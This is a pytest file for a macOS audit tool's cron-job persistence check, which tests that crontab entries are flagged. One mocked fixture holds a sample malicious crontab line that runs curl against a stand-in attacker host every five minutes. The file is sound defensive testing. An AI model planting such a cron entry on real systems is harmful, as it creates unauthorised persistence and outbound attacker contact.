"""Tests for mac_audit.checks.persistence.cron_jobs check.

Verifies that CronJobsCheck correctly detects user and system
crontab entries.
"""

from mac_audit.checks.persistence.cron_jobs import CronJobsCheck
from mac_audit.core.models import Status
from mac_audit.utils.command import CommandResult


class TestCronJobsCheck:
    """Tests for CronJobsCheck with mocked command output."""

    def test_no_cron_jobs_returns_pass(self, mocker, tmp_path):
        """No cron entries produces a PASS finding."""
        mocker.patch(
            "mac_audit.checks.persistence.cron_jobs.run_command",
            return_value=CommandResult(
                success=False, stdout="", stderr="no crontab for user",
                return_code=1,
            ),
        )
        mocker.patch(
            "mac_audit.checks.persistence.cron_jobs.Path",
        )
        check = CronJobsCheck()
        result = check.run()

        assert not result.error
        pass_findings = [f for f in result.findings if f.status == Status.PASS]
        assert len(pass_findings) >= 1

    def test_user_cron_jobs_returns_warning(self, mocker):
        """User cron entries produce a WARNING finding."""
        mocker.patch(
            "mac_audit.checks.persistence.cron_jobs.run_command",
            return_value=CommandResult(
                success=True,
                stdout="# comment\n*/5 * * * * /usr/bin/curl http://evil.com\n",
                stderr="", return_code=0,
            ),
        )
        check = CronJobsCheck()
        result = check.run()

        assert not result.error
        warn_findings = [f for f in result.findings if f.status == Status.WARNING]
        assert len(warn_findings) >= 1

    def test_check_metadata(self):
        """CronJobsCheck class attributes are correctly set."""
        assert CronJobsCheck.check_id == "persistence.cron_jobs"
        assert CronJobsCheck.section == "persistence"
